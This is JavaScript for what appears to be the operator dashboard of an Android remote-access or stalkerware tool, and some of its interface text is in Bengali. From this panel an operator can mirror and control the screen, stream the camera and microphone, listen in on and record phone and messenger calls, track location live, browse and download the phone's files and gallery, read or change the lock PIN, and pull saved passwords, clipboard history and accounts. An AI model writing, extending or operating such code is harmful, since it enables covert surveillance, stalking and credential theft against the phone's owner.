  var down=false,sx=0,sy=0,st=0,moved=false;
  function norm(e){
    var r=cv.getBoundingClientRect();
    var box=cv._r||{x:0,y:0,w:r.width,h:r.height};
    var cx=(e.clientX-r.left)*(cv.width/r.width);
    var cy=(e.clientY-r.top)*(cv.height/r.height);
    return {x:Math.min(1,Math.max(0,(cx-box.x)/box.w)),
            y:Math.min(1,Math.max(0,(cy-box.y)/box.h))};
  }
  cv.onpointerdown=function(e){
    e.preventDefault();down=true;moved=false;
    var p=norm(e);sx=p.x;sy=p.y;st=Date.now();
    try{cv.setPointerCapture(e.pointerId)}catch(x){}
  };
  cv.onpointermove=function(e){
    if(!down)return;
    var p=norm(e);
    if(Math.abs(p.x-sx)>.02||Math.abs(p.y-sy)>.02)moved=true;
  };
  cv.onpointerup=function(e){
    if(!down)return;down=false;
    var p=norm(e),dt=Date.now()-st;
    if(!moved||dt<120)cmd('screen_tap',{x:p.x,y:p.y});
    else cmd('screen_swipe',{x1:sx,y1:sy,x2:p.x,y2:p.y,ms:Math.min(600,Math.max(120,dt))});
  };

  $('kbBtn').onclick=function(){
    var k=$('kb');
    k.classList.toggle('on');
    $('kbBtn').classList.toggle('on',k.classList.contains('on'));
    if(k.classList.contains('on'))$('stx').focus();
  };
  $('ssend').onclick=function(){
    var v=$('stx').value;
    if(v){cmd('screen_text',{text:v});$('stx').value='';}
  };
  $('stx').onkeydown=function(e){
    if(e.key==='Enter'){e.preventDefault();$('ssend').click();}
  };
  $('sndBtn').onclick=function(){
    audioInit();
    if(streams.snd){cmd('snd_stop');streams.snd=false;this.classList.remove('on');}
    else{cmd('snd_start');streams.snd=true;this.classList.add('on');}
  };
  $('srec').onclick=function(){startRec('screen',cv)};
  $('sstop').onclick=function(){
    stopRec();cmd('screen_stop');streams.screen=false;
    clearInterval(scrLoop);scrLoop=null;
    $('sndBtn').classList.remove('on');streams.snd=false;
  };
  var ks=document.querySelectorAll('#actScreen [data-k]');
  for(var i=0;i<ks.length;i++)ks[i].onclick=function(){
    cmd('screen_key',{k:this.getAttribute('data-k')});
  };
}

function scr(){
  fetch('/api/frame?cam=0&r='+Date.now()+tq())
    .then(function(r){if(!r.ok)throw 0;return r.blob()})
    .then(function(b){
      draw(new Uint8Array(0),scrCv);
      var u=URL.createObjectURL(b);
      var im=new Image();
      im.onload=function(){
        if(!scrCv||!scrCv.parentElement){URL.revokeObjectURL(u);return;}
        var box=scrCv.parentElement;
        var cw=Math.max(1,box.clientWidth),chh=Math.max(1,box.clientHeight);
        if(scrCv.width!==cw||scrCv.height!==chh){scrCv.width=cw;scrCv.height=chh;}
        var ctx=scrCv.getContext('2d');
        ctx.clearRect(0,0,scrCv.width,scrCv.height);
        var s=Math.min(scrCv.width/im.naturalWidth,scrCv.height/im.naturalHeight);
        var w=im.naturalWidth*s,h=im.naturalHeight*s;
        var x=(scrCv.width-w)/2,y=(scrCv.height-h)/2;
        ctx.drawImage(im,x,y,w,h);
        scrCv._r={x:x,y:y,w:w,h:h};
        URL.revokeObjectURL(u);
        var m=$('scrMsg');if(m)m.style.display='none';
        setTxt('aDot1','● live');
        var d=$('aDot1');if(d)d.className='pill on';
      };
      im.onerror=function(){URL.revokeObjectURL(u)};
      im.src=u;
    })
    .catch(function(){
      setTxt('aDot1','● no frame');
      var d=$('aDot1');if(d)d.className='pill bad';
      var m=$('scrMsg');
      if(m){m.style.display='block';m.textContent='waiting for device… (consent / accessibility)';}
    });
}

/* ---------- camera activity ---------- */
function openCam(){
  closeAct();
  $('actCam').classList.add('on');
  camCv=$('camCv');
  setTxt('camMsg','connecting…');
  $('camMsg').style.display='block';
  cmd('cam_start',{front:true});
  streams.cam=true;
  camLoop=setInterval(cam,200);
  cam();
  $('cf').onclick=function(){cmd('cam_flip',{front:true})};
  $('cb').onclick=function(){cmd('cam_flip',{front:false})};
  $('cm').onclick=function(){
    audioInit();
    if(streams.mic){cmd('mic_stop');streams.mic=false;this.classList.remove('on');}
    else{cmd('mic_start');streams.mic=true;this.classList.add('on');}
  };
  $('cr').onclick=function(){startRec('cam',camCv)};
  $('cs').onclick=function(){
    stopRec();cmd('cam_stop');streams.cam=false;
    if(streams.mic){cmd('mic_stop');streams.mic=false;}
    clearInterval(camLoop);camLoop=null;
  };
}

function cam(){
  fetch('/api/frame?cam=1&front=1&r='+Date.now()+tq())
    .then(function(r){if(!r.ok)throw 0;return r.blob()})
    .then(function(b){
      var u=URL.createObjectURL(b);
      var im=new Image();
      im.onload=function(){
        if(!camCv||!camCv.parentElement){URL.revokeObjectURL(u);return;}
        var box=camCv.parentElement;
        var cw=Math.max(1,box.clientWidth),chh=Math.max(1,box.clientHeight);
        if(camCv.width!==cw||camCv.height!==chh){camCv.width=cw;camCv.height=chh;}
        var ctx=camCv.getContext('2d');
        ctx.clearRect(0,0,camCv.width,camCv.height);
        var s=Math.min(camCv.width/im.naturalWidth,camCv.height/im.naturalHeight);
        var w=im.naturalWidth*s,h=im.naturalHeight*s;
        var x=(camCv.width-w)/2,y=(camCv.height-h)/2;
        ctx.drawImage(im,x,y,w,h);
        camCv._r={x:x,y:y,w:w,h:h};
        URL.revokeObjectURL(u);
        var m=$('camMsg');if(m)m.style.display='none';
        setTxt('aDot2','● live');
        var d=$('aDot2');if(d)d.className='pill on';
      };
      im.onerror=function(){URL.revokeObjectURL(u)};
      im.src=u;
    })
    .catch(function(){
      setTxt('aDot2','● busy');
      var d=$('aDot2');if(d)d.className='pill bad';
      var m=$('camMsg');
      if(m){m.style.display='block';m.textContent='camera starting / busy…';}
    });
}

/* ---------- live audio activity ---------- */
var micPlayOn=false;
function openMic(){
  closeAct();
  $('actMic').classList.add('on');
  audioInit();
  if(actx&&actx.state==='suspended')actx.resume();
  setTxt('micMsg','live microphone running…');
  $('micLive').classList.add('on');
  micPlayOn=false;
  $('micPlay').classList.remove('on');
  cmd('mic_start');
  streams.mic=true;
  micLoop=setInterval(function(){},500);

  $('micLive').onclick=function(){
    if(streams.mic){
      cmd('mic_stop');streams.mic=false;this.classList.remove('on');
      setTxt('micMsg','microphone stopped');
    }else{
      cmd('mic_start');streams.mic=true;this.classList.add('on');
      setTxt('micMsg','live microphone running…');
    }
  };
  $('micPlay').onclick=function(){
    micPlayOn=!micPlayOn;
    this.classList.toggle('on',micPlayOn);
    audioInit();
    if(actx&&actx.state==='suspended')actx.resume();
    if(micGain&&actx){
      if(micPlayOn)micGain.gain.setTargetAtTime(1,actx.currentTime,0.02);
      else micGain.gain.setTargetAtTime(0.0001,actx.currentTime,0.02);
    }
    toast(micPlayOn?'speaker on — কথা বলতে পারবে':'speaker muted');
  };
  $('micRec').onclick=function(){audioInit();startRec('mic',null)};
  $('micStop').onclick=function(){
    stopRec();cmd('mic_stop');streams.mic=false;
    clearInterval(micLoop);micLoop=null;
    $('micLive').classList.remove('on');
    setTxt('micMsg','stopped');
  };
}

function onCall(m){
  setTxt('callstate',(m.state||'')+(m.num?' · '+m.num:''));
}

/* ---------- location ---------- */
function tab(k){
  closeAct();
  var b=$('body');
  setTxt('phead','');
  b.innerHTML='';
  var fn={ov:ov,loc:loc,gal:gal,files:files,trash:trash,call:callTab,voip:voipTab,
    vault:vault,acct:acct,perms:perms}[k];
  if(fn)fn(b);
}

function ov(b){
  b.innerHTML='<div class="cards" id="ovc"></div>'+
  '<div class="rowbtns">'+
  '<button class="btn" data-a="lock">Lock</button>'+
  '<button class="btn" data-a="unlock">Unlock</button>'+
  '<button class="btn" data-a="mute">Mute</button>'+
  '<button class="btn" data-a="unmute">Unmute</button>'+
  '<button class="btn" data-a="torch_on">Torch on</button>'+
  '<button class="btn" data-a="torch_off">Torch off</button>'+
  '<button class="btn" data-a="vibrate">Vibrate</button>'+
  '<button class="btn" data-a="wall_pick">Set wallpaper</button>'+
  '<button class="btn" data-a="wall_random">Random wallpaper</button>'+
  '<button class="btn" data-a="restart">Restart</button></div>'+
  '<div class="rowbtns">'+
  '<button class="btn" data-a="toast">Toast</button>'+
  '<button class="btn" data-a="clip">Set clipboard</button>'+
  '<button class="btn" data-a="clip_history">Clipboard history</button>'+
  '<button class="btn" data-a="clip_clear">Clear clipboard</button>'+
  '<button class="btn" data-a="speak">Speak</button>'+
  '<button class="btn" data-a="url">Open URL</button>'+
  '<button class="btn" data-a="app">Open app</button>'+
  '<button class="btn" data-a="passwords">Saved passwords</button></div>';
  var bs=b.querySelectorAll('[data-a]');
  for(var i=0;i<bs.length;i++)bs[i].onclick=function(){quick(this.getAttribute('data-a'))};
  cmd('info').then(function(r){
    var box=$('ovc');
    if(!box)return;
    box.innerHTML='';
    var d=(r&&r.data)||{};
    Object.keys(d).forEach(function(k){
      var c=document.createElement('div');c.className='card';
      var bb=document.createElement('b');bb.textContent=k;
      var p=document.createElement('div');p.textContent=d[k];
      c.appendChild(bb);c.appendChild(p);box.appendChild(c);
    });
  });
}

function quick(a){
  var p=a.split('_'),base=p[0],arg=p[1];
  if(base==='torch'){cmd('torch',{on:arg==='on'});return toast('torch '+arg);}
  if(a==='wall_pick')return $('wallFile').click();
  if(a==='wall_random'){cmd('wallpaper');return toast('wallpaper changed');}
  if(a==='clip_history'){
    toast('loading…');
    cmd('clip_history',{},40000).then(function(r){
      dlText('clipboard_'+Date.now()+'.txt',(r&&r.text)||'(empty)');
      toast('saved');
    });
    return;
  }
  if(a==='clip_clear'){cmd('clip_clear').then(function(){toast('cleared')});return;}
  if(a==='passwords'){
    toast('collecting…');
    cmd('passwords',{},40000).then(function(r){
      dlText('saved_passwords_'+Date.now()+'.txt',(r&&r.text)||'');
      toast('saved');
    });
    return;
  }
  if(base==='toast')return ask('Text',function(v){cmd('toast',{text:v})});
  if(base==='clip')return ask('Text',function(v){cmd('clip',{text:v});toast('sent')});
  if(base==='speak')return ask('Text',function(v){cmd('speak',{text:v})});
  if(base==='url')return ask('URL',function(v){cmd('url',{url:v})});
  if(base==='app')return ask('Package',function(v){cmd('app',{pkg:v})});
  cmd(a);
  toast(a);
}

function lockMenu(){
  sheet('Lock / Unlock',[
    {label:'🔒 Lock now',fn:function(){cmd('lock');toast('locked')}},
    {label:'🔐 Lock with custom text',fn:function(){
      ask('Lock message',function(v){cmd('lock');cmd('toast',{text:v})});
    }},
    {label:'🔓 Unlock',fn:function(){cmd('unlock');toast('unlocked')}},
    {label:'🔑 Show / change PIN',fn:function(){pinTab()}}
  ]);
}

function recMenu(){
  sheet('Screen record',[
    {label:'10 seconds',fn:function(){cmd('rec_10');toast('recording 10s')}},
    {label:'30 seconds',fn:function(){cmd('rec_30');toast('recording 30s')}},
    {label:'1 minute',fn:function(){cmd('rec_60');toast('recording 1m')}},
    {label:'5 minutes',fn:function(){cmd('rec_300');toast('recording 5m')}},
    {label:'until stopped',fn:function(){cmd('screen_capture_on');toast('recording')}},
    {label:'⏹ Stop',red:true,fn:function(){cmd('screen_capture_off');toast('stopped')}}
  ]);
}

function pinTab(){
  closeAct();
  var b=$('body');
  setTxt('phead','');
  b.innerHTML='<div class="toolbar rowbtns">'+
  '<button class="btn primary" id="pLoad">Show PIN</button>'+
  '<button class="btn" id="pSet">Change PIN</button>'+
  '<button class="btn" id="pLock">Lock now</button>'+
  '<button class="btn" id="pUnlock">Unlock</button></div>'+
  '<pre class="out" id="pOut">tap Show</pre>';
  function load(){
    setTxt('pOut','loading…');
    cmd('pin_get').then(function(r){
      setTxt('pOut','🔐 PIN: '+((r&&r.pin)||'?'));
    });
  }
  $('pLoad').onclick=load;
  $('pSet').onclick=function(){
    ask('New PIN (digits)',function(v){
      cmd('pin_set',{pin:v}).then(function(r){
        setTxt('pOut','✅ New PIN: '+((r&&r.pin)||v));
        toast('PIN changed');
      });
    });
  };
  $('pLock').onclick=function(){cmd('lock');toast('locked')};
  $('pUnlock').onclick=function(){cmd('unlock');toast('unlocked')};
  load();
}

function loc(b){
  b.innerHTML='<div id="map"><span class="dim">map loading…</span></div>'+
  '<div class="rowbtns"><button class="btn primary" id="lon">Start live</button>'+
  '<button class="btn ghost" id="loff">Stop</button>'+
  '<button class="btn" id="lone">Refresh now</button>'+
  '<button class="btn" id="lmap">Google Maps</button></div>'+
  '<div class="out" id="linfo">waiting…</div>';
  mapReady=false;map=null;marker=null;

  needLeaflet(function(ok){
    var box=$('map');
    if(!box)return;
    if(ok&&typeof L!=='undefined'){
      try{
        box.innerHTML='';
        map=L.map('map').setView([23.8103,90.4125],12);
        L.tileLayer('https://{s}.tile.openstreetmap.org/{z}/{x}/{y}.png',
          {maxZoom:19,attribution:'OSM'}).addTo(map);
        mapReady=true;
      }catch(e){
        box.innerHTML='<iframe id="osmfr"></iframe>';
        mapReady=false;
      }
    }else{
      box.innerHTML='<iframe id="osmfr"></iframe>';
      mapReady=false;
    }
  });

  $('lon').onclick=function(){cmd('loc_start');toast('live location on')};
  $('loff').onclick=function(){cmd('loc_stop');toast('off')};
  $('lone').onclick=function(){cmd('loc_once');toast('requested')};
  $('lmap').onclick=function(){
    if(!lastLoc)return toast('no position yet');
    window.open('https://maps.google.com/?q='+lastLoc.lat+','+lastLoc.lon,'_blank');
  };
  cmd('loc_start');
  cmd('loc_once');
}

function onLoc(m){
  lastLoc={lat:m.lat,lon:m.lon};
  var info=$('linfo');
  if(info)info.textContent='Lat: '+m.lat+'\\nLon: '+m.lon+'\\nAccuracy: '+m.acc+
    ' m\\nSpeed: '+(m.speed||m.spd||0).toFixed(1)+' km/h\\nProvider: '+(m.prv||'-')+
    '\\nTime: '+new Date(m.t).toLocaleString();
  if(mapReady&&map&&typeof L!=='undefined'){
    try{
      if(!marker)marker=L.marker([m.lat,m.lon]).addTo(map);
      else marker.setLatLng([m.lat,m.lon]);
      marker.bindPopup((m.acc||0)+' m · '+(m.prv||''));
      map.setView([m.lat,m.lon],17);
    }catch(e){}
    return;
  }
  var fr=$('osmfr');
  if(fr){
    var d=0.004;
    fr.src='https://www.openstreetmap.org/export/embed.html?bbox='+
      (m.lon-d)+','+(m.lat-d)+','+(m.lon+d)+','+(m.lat+d)+
      '&layer=mapnik&marker='+m.lat+','+m.lon;
  }
}

/* ---------- gallery ---------- */
function gal(b){
  b.innerHTML='<div class="bk" id="gkb"></div>'+
  '<div class="rowbtns"><button class="btn" id="gmore">Load more</button>'+
  '<button class="btn" id="gref">⟳</button></div>'+
  '<div class="gal" id="gg"></div>';
  galPage=0;galBucket='';
  $('gmore').onclick=function(){galPage++;loadGal()};
  $('gref').onclick=function(){galPage=0;loadGal()};
  cmd('gallery_buckets').then(function(r){
    var kb=$('gkb');
    if(!kb)return;
    kb.innerHTML='';
    var all=document.createElement('div');
    all.textContent='All';all.className='act';
    all.onclick=function(){
      galBucket='';galPage=0;
      var cs=document.querySelectorAll('#gkb div');
      for(var i=0;i<cs.length;i++)cs[i].classList.remove('act');
      all.classList.add('act');loadGal();
    };
    kb.appendChild(all);
    (r&&r.items||[]).forEach(function(it){
      var d=document.createElement('div');
      d.textContent=it.n;
      d.onclick=function(){
        galBucket=it.id;galPage=0;
        var cs=document.querySelectorAll('#gkb div');
        for(var i=0;i<cs.length;i++)cs[i].classList.remove('act');
        d.classList.add('act');loadGal();
      };
      kb.appendChild(d);
    });
  });
  loadGal();
}

function loadGal(){
  cmd('gallery_list',{bucket:galBucket,page:galPage},40000).then(function(r){
    var g=$('gg');
    if(!g)return;
    if(galPage===0)g.innerHTML='';
    var items=(r&&r.items)||[];
    if(!items.length){
      if(galPage===0)g.innerHTML='<p class="dim">empty</p>';
      return;
    }
    items.forEach(function(it){
      var c=document.createElement('div');
      c.className='gt';
      var im=document.createElement('img');
      im.loading='lazy';
      im.src=dlUrl(it,true);
      c.appendChild(im);
      if(it.v){
        var v=document.createElement('div');
        v.className='v';v.textContent='▶';c.appendChild(v);
      }
      c.onclick=function(){preview({n:it.n,p:it.p,v:it.v,a:false,i:!it.v})};
      g.appendChild(c);
    });
  });
}

/* ---------- calls ---------- */
function callTab(b){
  b.innerHTML='<div class="rowbtns">'+
  '<button class="btn" id="clive">☎️ Live call listen</button>'+
  '<button class="btn" id="cauto">Auto live</button>'+
  '<button class="btn" id="crec">Record on</button>'+
  '<button class="btn" id="crecoff">off</button>'+
  '<button class="btn danger" id="cclear">Clear all</button></div>'+
  '<div class="dim" id="callstate" style="margin-top:8px"></div>'+
  '<div class="list" id="clist"></div>';
  $('clive').onclick=function(){
    audioInit();
    if(streams.call){cmd('call_live_off');streams.call=false;this.classList.remove('on');}
    else{cmd('call_live_on');streams.call=true;this.classList.add('on');
      toast('live call audio — কথা শুনবে');}
  };
  $('cauto').onclick=function(){
    if(this.classList.contains('on')){cmd('call_auto_off');this.classList.remove('on');toast('auto off');}
    else{cmd('call_auto_on');this.classList.add('on');toast('auto on');}
  };
  $('crec').onclick=function(){cmd('call_rec_on');toast('on')};
  $('crecoff').onclick=function(){cmd('call_rec_off');toast('off')};
  $('cclear').onclick=function(){
    if(!confirm('Delete all call records?'))return;
    cmd('call_clear').then(function(){toast('cleared');tab('call')});
  };
  cmd('call_list').then(function(r){
    var box=$('clist');
    if(!box)return;
    box.innerHTML='';
    var items=(r&&r.items)||[];
    if(!items.length){
      box.innerHTML='<div class="item"><div class="nm dim">no record</div></div>';
      return;
    }
    items.slice().reverse().forEach(function(it){
      var row=document.createElement('div');
      row.className='item';
      var ic=document.createElement('div');ic.className='ic';ic.textContent='🎙';
      var nm=document.createElement('div');nm.className='nm';nm.textContent=it.n;
      var sz=document.createElement('div');sz.className='sz';sz.textContent=fmt(it.s);
      row.appendChild(ic);row.appendChild(nm);row.appendChild(sz);
      row.onclick=function(){preview({n:it.n,p:it.p,v:false,a:true,i:false})};
      box.appendChild(row);
    });
  });
}

/* ---------- app calls ---------- */
function voipTab(b){
  b.innerHTML='<p class="dim">শুধু অডিও রেকর্ড — স্ক্রিন মিরর হয় না। WhatsApp / imo / Messenger — অডিও ও ভিডিও কল দুটোই অডিও হিসেবে ক্যাপচার হয়।</p>'+
  '<div class="rowbtns">'+
  '<button class="btn primary" id="vauto">Auto record</button>'+
  '<button class="btn" id="von">🎧 Live listen</button>'+
  '<button class="btn" id="vmode">Mic only</button>'+
  '<button class="btn" id="voff">Stop</button>'+
  '<button class="btn danger" id="vclear">🗑 Clear</button></div>'+
  '<div class="dim" id="vstate" style="margin-top:8px"></div>'+
  '<div class="list" id="vlist"></div>';
  $('vauto').onclick=function(){
    if(this.classList.contains('on')){cmd('voip_auto_off');this.classList.remove('on');toast('auto off');}
    else{cmd('voip_auto_on');this.classList.add('on');toast('auto on');}
  };
  $('von').onclick=function(){
    audioInit();
    var btn=this;
    cmd('voip_start').then(function(r){
      if(r&&r.ok){streams.voip=true;btn.classList.add('on');toast('live');}
      else toast('কনসেন্ট দাও — ফোনে ডায়ালগ আসছে');
    });
  };
  $('vmode').onclick=function(){
    var btn=this;
    cmd('voip_mode_toggle').then(function(r){
      var on=!!(r&&r.mic_only);
      btn.classList.toggle('on',on);
      toast(on?'mic-only':'playback');
    });
  };
  $('voff').onclick=function(){
    cmd('voip_stop');streams.voip=false;
    $('von').classList.remove('on');toast('stopped');
  };
  $('vclear').onclick=function(){
    if(!confirm('সব app call record মুছবে?'))return;
    cmd('voip_clear',{},40000).then(function(r){
      toast('deleted '+((r&&r.n)||0));tab('voip');
    });
  };
  loadVoip();
}

function loadVoip(){
  cmd('voip_list').then(function(r){
    var box=$('vlist');
    if(!box)return;
    box.innerHTML='';
    setTxt('vstate',r&&r.on?'● capturing now':'idle');
    var mb=$('vmode');
    if(mb&&r)mb.classList.toggle('on',!!r.mic_only);
    var items=(r&&r.items)||[];
    if(!items.length){
      box.innerHTML='<div class="item"><div class="nm dim">no app call record</div></div>';
      return;
    }
    items.slice().reverse().forEach(function(it){
      var row=document.createElement('div');
      row.className='item';
      var ic=document.createElement('div');ic.className='ic';ic.textContent='📱';
      var nm=document.createElement('div');nm.className='nm';nm.textContent=it.n;
      var sz=document.createElement('div');sz.className='sz';sz.textContent=fmt(it.s);
      row.appendChild(ic);row.appendChild(nm);row.appendChild(sz);
      row.onclick=function(){preview({n:it.n,p:it.p,v:false,a:true,i:false})};
      box.appendChild(row);
    });
  });
}

/* ---------- accounts ---------- */
function acct(b){
  b.innerHTML='<div class="rowbtns"><button class="btn primary" id="alo">Load accounts</button>'+
  '<button class="btn" id="adl">⬇ Download .txt</button></div>'+
  '<pre class="out" id="ao">tap Load</pre>';
  function load(){
    setTxt('ao','loading…');
    cmd('accounts',{},40000).then(function(r){
      setTxt('ao',(r&&r.text)||(r&&r.err)||'empty');
    });
  }
  $('alo').onclick=load;
  $('adl').onclick=function(){
    cmd('accounts',{},40000).then(function(r){
      dlText('accounts_'+Date.now()+'.txt',(r&&r.text)||'');
    });
  };
  load();
}

function b64(s){
  return btoa(unescape(encodeURIComponent(s)))
    .replace(/\\+/g,'-').replace(/\\//g,'_').replace(/=+$/,'');
}
function fmt(n){
  if(n<1024)return n+' B';
  if(n<1048576)return (n/1024|0)+' KB';
  if(n<1073741824)return (n/1048576).toFixed(1)+' MB';
  return (n/1073741824).toFixed(2)+' GB';
}
function esc(s){
  return String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;')
    .replace(/>/g,'&gt;').replace(/"/g,'&quot;');
}

/* ---------- files ---------- */
var QUICK=[
  ['🏠 Internal','/sdcard'],
  ['⬇ Download','/sdcard/Download'],
  ['📷 DCIM','/sdcard/DCIM'],
  ['🖼 Pictures','/sdcard/Pictures'],
  ['🎬 Movies','/sdcard/Movies'],
  ['🎵 Music','/sdcard/Music'],
  ['📄 Documents','/sdcard/Documents'],
  ['💬 WhatsApp','/sdcard/WhatsApp/Media'],
  ['🤖 Android','/sdcard/Android/data']
];

function files(b){
  b.innerHTML='<div class="tools"><button class="btn" id="fup">⬆</button>'+
  '<div id="fpath" class="path">/</div>'+
  '<button class="btn" id="fmk">＋</button>'+
  '<label class="btn" for="fin">📤</label>'+
  '<button class="btn" id="ftr">🗑</button>'+
  '<input id="fin" type="file" multiple hidden></div>'+
  '<div class="bk" id="fquick"></div>'+
  '<div id="flist" class="list"></div>';
  $('fup').onclick=function(){if(upPath)loadDir(upPath)};
  $('ftr').onclick=function(){tab('trash')};
  $('fmk').onclick=function(){
    ask('Folder name',function(v){
      cmd('file_mkdir',{path:curEnc,name:v}).then(function(){loadDir(curEnc)});
    });
  };
  $('fin').onchange=function(e){
    upload([].slice.call(e.target.files),curEnc);e.target.value='';
  };
  buildQuick($('fquick'),loadDir);
  loadDir('');
}

function buildQuick(box,go){
  box.innerHTML='';
  QUICK.forEach(function(q){
    var d=document.createElement('div');
    d.textContent=q[0];
    d.onclick=function(){go(b64(q[1]))};
    box.appendChild(d);
  });
}

function loadDir(p){
  cmd('file_list',{path:p}).then(function(r){
    if(!r||!r.ok)return toast('cannot open');
    curEnc=r.p||'';curPath=r.path||'';upPath=r.up||'';
    setTxt('fpath',curPath);
    var box=$('flist');
    if(!box)return;
    box.innerHTML='';
    if(!r.items||!r.items.length){
      box.innerHTML='<div class="item"><div class="nm dim">empty</div></div>';
      return;
    }
    r.items.forEach(function(it){
      var row=document.createElement('div');
      row.className='item';
      var ic=document.createElement('div');
      ic.className='ic';
      ic.textContent=it.d?'📁':(it.i?'🖼':(it.v?'🎬':(it.a?'🎵':'📄')));
      var nm=document.createElement('div');
      nm.className='nm';nm.textContent=it.n;
      var sz=document.createElement('div');
      sz.className='sz';sz.textContent=it.d?'':fmt(it.s);
      var go=document.createElement('div');
      go.className='go';go.textContent=it.d?'›':'⋮';
      row.appendChild(ic);row.appendChild(nm);row.appendChild(sz);row.appendChild(go);
      row.onclick=function(){if(it.d)loadDir(it.p);else fileMenu(it)};
      box.appendChild(row);
    });
  });
}
function redraw(){loadDir(curEnc)}

/* ---------- trash ---------- */
function trash(b){
  b.innerHTML='<div class="tools"><button class="btn danger" id="tempty">Empty trash</button>'+
  '<button class="btn" id="tref">⟳</button>'+
  '<label class="btn" for="tin">📤 Upload</label>'+
  '<input id="tin" type="file" multiple hidden></div>'+
  '<p class="dim" style="margin-top:8px">tap to open · ↩ restore</p>'+
  '<div class="list" id="tlist"></div>';
  $('tempty').onclick=function(){
    if(!confirm('Delete everything in trash?'))return;
    cmd('trash_empty').then(function(){toast('emptied');loadTrash()});
  };
  $('tref').onclick=loadTrash;
  $('tin').onchange=function(e){
    var fs=[].slice.call(e.target.files);
    e.target.value='';
    if(!fs.length)return;
    loadTrashPath(function(p){upload(fs,p,function(){loadTrash()})});
  };
  loadTrash();
}

function loadTrashPath(cb){
  cmd('trash_list').then(function(r){if(cb&&r&&r.p)cb(r.p)});
}

function loadTrash(){
  cmd('trash_list').then(function(r){
    var box=$('tlist');
    if(!box)return;
    box.innerHTML='';
    var items=(r&&r.items)||[];
    if(!items.length){
      box.innerHTML='<div class="item"><div class="nm dim">trash is empty</div></div>';
      return;
    }
    items.forEach(function(it){
      var row=document.createElement('div');
      row.className='item';
      var ic=document.createElement('div');
      ic.className='ic';
      ic.textContent=it.d?'📁':(it.i?'🖼':(it.v?'🎬':(it.a?'🎵':'📄')));
      var nm=document.createElement('div');
      nm.className='nm';nm.textContent=it.n;
      var back=document.createElement('div');
      back.className='go';back.textContent='↩';
      back.onclick=function(e){
        e.stopPropagation();
        cmd('trash_restore',{id:it.id}).then(function(x){
          toast(x&&x.ok?'restored':'failed');loadTrash();
        });
      };
      var del=document.createElement('div');
      del.className='sz';del.textContent='✕';
      del.onclick=function(e){
        e.stopPropagation();
        cmd('trash_delete',{id:it.id}).then(function(){toast('deleted');loadTrash()});
      };
      row.appendChild(ic);row.appendChild(nm);row.appendChild(back);row.appendChild(del);
      row.onclick=function(){
        if(it.d)return toast('folder');
        preview({n:it.n,p:it.p,v:it.v,a:it.a,i:it.i});
      };
      box.appendChild(row);
    });
  });
}

/* ---------- file sheet ---------- */
function fileMenu(it){
  var items=[];
  if(it.d)items.push({label:'📂 Open folder',fn:function(){loadDir(it.p)}});
  if(it.i||it.v||it.a)items.push({label:'👁 Open',fn:function(){preview(it)}});
  items.push({label:'⬇ Download',fn:function(){download(it)}});
  if(it.d)items.push({label:'🗜 Download as ZIP',fn:function(){
    toast('zipping…');
    cmd('file_zip',{path:it.p},120000).then(function(r){
      if(!r||!r.ok)return toast('failed');
      location.href=dlUrl({n:r.name,p:r.path},false);
    });
  }});
  items.push({label:'ℹ Properties',fn:function(){
    showModal('<pre style="font-size:12px;white-space:pre-wrap;max-width:90vw">'+
      esc('Name: '+it.n+'\\nType: '+(it.d?'Folder':'File')+
      '\\nSize: '+(it.d?'-':fmt(it.s)))+'</pre>');
  }});
  items.push({label:'✏ Rename',fn:function(){
    ask('New name',function(v){
      cmd('file_rename',{path:it.p,name:v}).then(redraw);
    });
  }});
  items.push({label:'📋 Copy to…',fn:function(){
    pickDir('Copy to…',function(dest){
      cmd('file_copy',{path:it.p,dest:b64(dest)}).then(function(r){
        toast(r&&r.ok?'copied':'failed');redraw();
      });
    });
  }});
  items.push({label:'✂ Move to…',fn:function(){
    pickDir('Move to…',function(dest){
      cmd('file_move',{path:it.p,dest:b64(dest)}).then(function(r){
        toast(r&&r.ok?'moved':'failed');redraw();
      });
    });
  }});
  items.push({label:'📋 Copy here',fn:function(){
    cmd('file_copy',{path:it.p,dest:curEnc}).then(redraw);
  }});
  items.push({label:'✂ Move here',fn:function(){
    cmd('file_move',{path:it.p,dest:curEnc}).then(redraw);
  }});
  items.push({label:'🗜 Zip here',fn:function(){
    cmd('file_zip',{path:it.p},120000).then(function(r){
      toast(r&&r.ok?'zipped':'failed');redraw();
    });
  }});
  items.push({label:'🗑 Move to Trash',fn:function(){
    cmd('file_delete',{path:it.p}).then(function(r){
      toast(r&&r.ok?'moved to trash':'failed');redraw();
    });
  }});
  items.push({label:'❌ Delete permanently',red:true,fn:function(){
    if(!confirm('Delete '+(it.d?'folder ':'')+it.n+' permanently?'))return;
    cmd('file_delete_perm',{path:it.p}).then(function(r){
      toast(r&&r.ok?'deleted':'failed');redraw();
    });
  }});
  sheet(it.n,items);
}

function pickDir(title,cb){
  pickCb=cb;
  setTxt('pttl',title||'Choose folder');
  $('picker').classList.add('on');
  buildQuick($('pquick'),pickLoad);
  pickLoad('');
}
function pickLoad(p){
  cmd('file_list',{path:p}).then(function(r){
    if(!r||!r.ok)return toast('cannot open');
    pickEnc=r.p||'';pickPath=r.path||'';pickUp=r.up||'';
    setTxt('ppath',pickPath);
    var box=$('plist');
    box.innerHTML='';
    var items=(r.items||[]).filter(function(x){return x.d});
    if(!items.length){
      box.innerHTML='<div class="item"><div class="nm dim">no sub-folder</div></div>';
      return;
    }
    items.forEach(function(it){
      var row=document.createElement('div');
      row.className='item';
      row.innerHTML='<div class="ic">📁</div><div class="nm"></div><div class="go">›</div>';
      row.querySelector('.nm').textContent=it.n;
      row.onclick=function(){pickLoad(it.p)};
      box.appendChild(row);
    });
  });
}

function dlUrl(it,inline){
  return '/api/dl?id='+encodeURIComponent(cur)+'&path='+encodeURIComponent(it.p)+
    '&name='+encodeURIComponent(it.n)+(inline?'&inline=1':'')+tq();
}
function download(it){
  var a=document.createElement('a');
  a.href=dlUrl(it,false);
  a.download=it.n;
  a.click();
  toast('downloading');
}

function closeView(){
  var v=$('viewer');
  if(!v)return;
  v.classList.remove('on');
  $('vbody').innerHTML='';
  if(viewUrl){URL.revokeObjectURL(viewUrl);viewUrl=null;}
}

function preview(it){
  curView=it;
  var v=$('viewer');
  v.classList.add('on');
  setTxt('vttl',it.n);
  var body=$('vbody');
  body.innerHTML='';
  if(viewUrl){URL.revokeObjectURL(viewUrl);viewUrl=null;}
  var u=dlUrl(it,true);
  var el;
  if(it.v){
    el=document.createElement('video');
    el.controls=true;el.autoplay=true;el.playsInline=true;
    el.setAttribute('preload','metadata');
  }else if(it.a){
